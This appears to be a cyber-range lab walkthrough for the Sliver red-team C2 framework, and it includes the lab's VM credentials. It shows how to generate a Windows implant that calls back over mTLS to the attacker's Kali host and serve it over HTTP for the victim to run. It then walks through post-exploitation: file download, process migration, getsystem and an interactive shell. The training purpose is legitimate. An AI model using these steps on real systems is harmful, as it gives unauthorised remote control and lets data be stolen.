## **INTRODUCTION**

**Sliver** is an open-source red team framework for performing security testing. The tool is written in the Go language. The implant that is generated from sliver is the actual malicious code that takes remote access to the target. Implants also called slivers are built for these OS: Windows, Linux, and macOS, and all other OS that compile the go language. The implants support C2 connection over HTTP, HTTPS, DNS, and WireGuard.The Github link for this framework is: **https://github.com/BishopFox/sliver/wiki**

**Features of Sliver**

- Dynamic code generation
    
- Compile-time obfuscation
    
- Multiplayer-mode
    
- Staged and Stageless payloads
    
- Procedurally generated C2 over HTTP(S)
    
- DNS canary blue team detection
    
- Secure C2 over mTLS, WireGuard, HTTP(S), and DNS
    
- Fully scriptable using JavaScript/TypeScript or Python
    
- Windows process migration, process injection, user token manipulation
    
- In-memory .NET assembly execution
    
- COFF/BOF in-memory loader
    
- TCP and named pipe pivots
    

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM that can be used for receiving reverse connections.

Browser-based access is provided via the web service for GUI and ssh service for web shell.

|**VM**|**IP**|**Username**|**Password**|
|---|---|---|---|
|Kali|192.168.125.200|kali|password|
|Windows|192.168.125.150|administrator|Sliveradmin55|

For VPN access steps see the Rules section.

## **SLIVER ATTACK & USAGE**

Let's open the kali ssh service to access the Sliver framework. Then you go to root with **sudo su** command and ensure you are in the root directory. I have already installed the Sliver server in this directory. Type **ls** to list files and you will see a server file and a client file.  

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/2be97289_sliver01.png)

Execute it with the following command: **./sliver-server**

You will see the following output like the image below.

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/7c0c50fb_sliverstart.png)

Type **help** for showing all the possible options to use and their descriptions on the right side of each command.

First, you have some simple commands to manage the Sliver terminal like below.

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/6abeb7be_simplecommands.png)

Then you have generic commands in the image below.

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/82656853_genericcommands.png)

And when the multiplayer mode is enabled, these are the commands.

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/56d73feb_multiplayercommands.png)

We want to build a payload to send to the target windows machine and gain access. If you see carefully in the generic **help** options there is a command named **generate**. This command helps us generate a payload where we can specify what type of OS we want the payload to be built for. We can use the **help** command to look at the various options we have to **generate** payloads under **usage**. 

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/cc43f38e_sliver-franko-01.png)![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/c2d6759a_sliver-franko-02.png)

> ### **NOTE**: I have built the payload and saved it to the directory: **/home/kali/Downloads/.** The reason for this is that when Sliver generates its payloads it requires internet access to download and compile some of the payload components. If you install Sliver on your local machine the command below will work perfectly as long as you have internet access on your machine.

The full command to create a payload for Windows is shown below : 

```
generate --mtls 192.168.125.200 --save /home/kali/Downloads/hack.exe
```

**--mtls** is the listener that will hold the connection to the sliver c2 server so we can command the target.

There are 4 types of listeners as below :

- HTTP(S)
    
- DNS
    
- WIreGuard
    
- mTLS
    

If you want to build a payload with an HTTP listener you should include the **--http** option in the command otherwise it will not work the connection back.

After the **mtls** option, I have put the IP of the kali machine, which is the listener IP, and then **--save** for the output directory to where the payload is to be saved. The generation of the payload can take as long as 2 minutes or less, but in our case, you don't need to wait because I have built and saved it to the directory above. 

This is how it looks when a payload is built in Sliver if we had internet access.

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/112cb83e_generatedpayload.png)

In the above case, it took almost 1 minute to be built and saved it to the directory specified in the command with the name **hack.exe**. As you can see from the image, the payload is called also implant. If you want to see other implant names and types just type **implants** on the sliver terminal like below. 

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/004814d7_implantswindows.png)

It will show you two types :

- beacon
    
- session
    

The **beacon mode** implements an asynchronous communication where the payload checks in if the server has retrieved the tasks, executed them, and return the results on your screen. In the other mode, the **session mode** creates a real-time interaction with the target using a persistent connection in many cases.

We can now start a listener to be able to catch the connection back on the server side. To do this we type **mtls** since we have created a payload with mtls listener. Type **jobs** if you want to see the listeners you have started. 

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/d4a37daf_startlistener.png)

Start another ssh session on the Kali box, then go to the downloads folder and give full permissions to access the payload with the following command : `sudo chmod 777 hack.exe`

Then we need to host this payload with a simple python server so we can transfer it to the target machine.

Type command : `python -m http.server`

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/2253e34c_hostpayload.png)

Start a session on the Windows machine and then open Google Chrome. On the URL address bar, visit the following IP : `http://192.168.125.200:8000`

Download the payload we created and execute it. 

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/4a846985_downloadingpayload.png)

Boom we have the connection back as in the image below.

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/a608b02f_connectsession.png)

The command for interacting with the session is **use** and the **id number** as in the image above. You can also connect with a session with the command: **sessions -i ID**

In this case, it will be **sessions -i c2305dc9**

If you have many sessions you can list them by typing **sessions** command.

Type **help** and another table with help options will come on your screen bigger than the table info in the beginning. Some commands to play with the target are :

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/5bd5b090_slivercommandsshell.png)

Type **whoami** and then **pwd** and see the result in real-time.

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/4b0f45a0_whoamiandpwdcommand.png)

Now try to do any other command you wish. If you want more help with a command you type **help whoami** or help and the command you wish to see its options. 

Executing a calculator is a fun command. Do it like this : `execute calc.exe`

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/6ded5a87_executecaclexe.png)

Switch to the windows machine and you will see a calculator has popped up.

Now screenshot it with command **screenshot**. The screenshot is saved by default in **tmp** directory as it will say in the Sliver terminal. 

You can see network information with **ifconfig** or network connection with **netstat** command.

To download anything from the target you can use the **download** command that requires the name of the file you want to download and the local directory you want to save it on kali. 

```
download desktop.ini /home/kali/Downloads/
```

If you want to migrate to another process, you can list out the running processes using the **ps** command and then type **migrate <PID>** to migrate into the target process.

```
migrate 836
```

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/445d355c_migrateproccess.png)

In my case the process for the user Administrator was 836, but in your case, it may be a different PID (Process ID), and also the name of the implant in **red** may be different. 

If you want to see what privilege the process your session has, type : `getprivs`

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/fe09b4b0_getprivscommand.png)

Seems like we are running in a high privilege process.

Now to open another session as NT AUTHORITY, type : `getsystem`

And use the **use** command to interact with the new session again.

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/fe94f4ce_getsystemcommand.png)

So far there is an important command that we have not yet covered, which is, the shell command. Note this is not an OPSEC command to do which even Sliver will tell you.

Type : `shell`

And then **y** for **yes**, an interactive shell will open and you can do anything you want but only shell commands for Windows you can send, because we are not anymore in Sliver terminal. Type **whoami /all** or **dir** for listing directories in windows.

![](https://cdn.cyberranges.com/public/user/62b461b024b42e000745b767/a09681b4_getshell.png)

To exit from the shell, just type the **exit** command.

**Note**: The creation of the beacon mode is the same as the session mode. If you want to create a beacon payload type the same generate command but this time add beacon before the listener like below. Don't forget since we don't have access to the internet we can't build the payload in Kali. 

```
generate beacon --mtls 192.168.125.200 --save /home/kali/Downloads/hack.exe
```

**The conclusion is that Sliver is a good c2 framework used for red team operations.**